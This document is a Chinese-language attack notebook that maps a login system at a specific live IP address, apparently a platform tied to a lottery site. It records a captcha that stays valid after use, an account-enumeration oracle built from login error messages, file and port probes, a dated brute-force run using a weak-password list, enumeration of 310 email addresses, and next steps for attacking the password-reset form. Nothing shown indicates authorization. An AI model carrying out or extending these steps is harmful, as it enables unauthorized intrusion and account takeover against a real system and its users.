# 121.54.163.41 极速代下云数据平台

同网段但**独立程序**（非管家婆自研 PHP），与彩站共用 IP 段不代表共用凭据。

## 路由发现

```
GET /            → 302 Location: /service/
GET /service/    → 302 → /login.html（3284B）
GET /login.html  → 登录页
```

登录表单：`<form id="form_login" onsubmit="return false;">`，提交走 `$.post('/login/', ...)`，字段：

```
email  password  auth_code  login_platform  ajax_do
```

`login_platform` 由 JS 填 `navigator.platform`（无校验意义）。`/static/js/user.js` 里还有 `MobileUser.ctl='/login/findpwd.php'`（找回密码分支）。

## 验证码机制（已实测可用）

```
GET /include/AuthImage.php
→ image/jpeg（实为 PNG）+ Set-Cookie: PHPSESSID=...
```

- 裸 socket 收到的 body 带 chunked 前缀，PNG 起点找 `\x89PNG`，终点 `b"IEND\xaeB`\x82"+8`。
- **验证码大小写不敏感**（`FAMA` / `fama` / `Fama` 结果一致）。
- **校验通过后不失效**：同一个 `PHPSESSID` 可以连续提交任意多次，只算一次 OCR 成本。这使密码爆破从「一次一图」降到「一图跑整本字典」。

## 账号枚举 oracle（已验证）

| 返回 message | 含义 |
|---|---|
| `数据不能为空！` | 缺字段 |
| `验证码错误！` | 图没读对，重取 |
| `帐号未注册或不可用！` | **该邮箱不存在** |
| `帐号未激活，请到邮箱激活帐号后再登录！` | **该邮箱存在但未激活** |
| `验证码错误` 消失且出现其他提示 | 账号有效，密码错误 |

`test@test.com` 是已知存在的账号（未激活）。注册页 `/register/` 返回 403，`/register.html` 404 —— 注册入口被关或改名。

## 可读文件（oracle）

```
/include/config.php    200 / 13B（BOM+空 JSON）
/include/db.php        200 / 13B
/include/function.php  200 / 5B
/include/AuthImage.php 200 / PNG
/data/  /static/       403（目录存在）
/admin/ /manage/ /upload/ /vendor/ /runtime/   404
```

`.git`、`.env`、`config.php.bak/~/.swp/.txt/.phps`、`/backup.zip` 全部 404 —— 这台没有源码泄漏面，别在这些变体上耗时间。

## 注意

`include/config.php` / `db.php` 只回 13B 空 JSON，不是 PHP 源码泄漏，只是脚本被直接访问时无输出。**不要把 200 当成可读源码**，源文件读不出。

## 端口（实测）

```
80    nginx 业务
443   nginx 业务
8888  纯 nginx 空站（全路径 404 / 静态资源 200，非宝塔）
```

21/22/888/3306/6379/14582/13116 **全关**。

## 爆破实测（2026-10-28）

用不失效的验证码 `DBZV`（session `PHPSESSID=pgnfgd16fnbruja9vtrqspd7b4`）对 `test@test.com` 跑 30 个常见弱口令 + 额外 20 个：

```
123456 admin admin123 Admin@123 test123 12345678 password abc123 qwe123x
111111 root 888888 123123 abc123456 test@123 Aa123456 a123456 123456a
123qwe qwerty admin888 admin@123 root123 123qaz qazwsx 1qaz2wsx
passw0rd Password1 test1234 1234567890
```

**全部返回「帐号未激活」——没有一个返回「密码错误」**。证实：这个系统**先查激活状态、通过后才验密码**，未激活账号的密码字典完全无效。

→ 必须先把账号激活，才能爆破。这是这条线唯一的卡点。

## 邮箱枚举实测（310 个）

前缀集：`admin root test info service support kefu cs boss owner web mail system op dev manager master user vip agent daili proxy shop pay finance data api yuan zhang li wang`
域名集：`qq.com 163.com 126.com gmail.com sina.com sohu.com aliyun.com foxmail.com hotmail.com outlook.com`

结果：只命中 2 个，都是未激活：
```
test@test.com      帐号未激活
test@gmail.com     帐号未激活
```

→ 运维没用自己的常用邮箱注册，或者用了非常规域名。纯字典枚举这条路走不通。

## `/login/findpwd.php` 字段名未摸到

试过全返回「邮箱不能为空」：`email` `mail` `account` `useremail` `u` `user` `username`

→ 真实字段名未知。可能不是邮箱字段而是别的东西（手机号？订单号？）。下一步试 `phone`/`mobile`/`tel`/`user_tel`/`contact`。
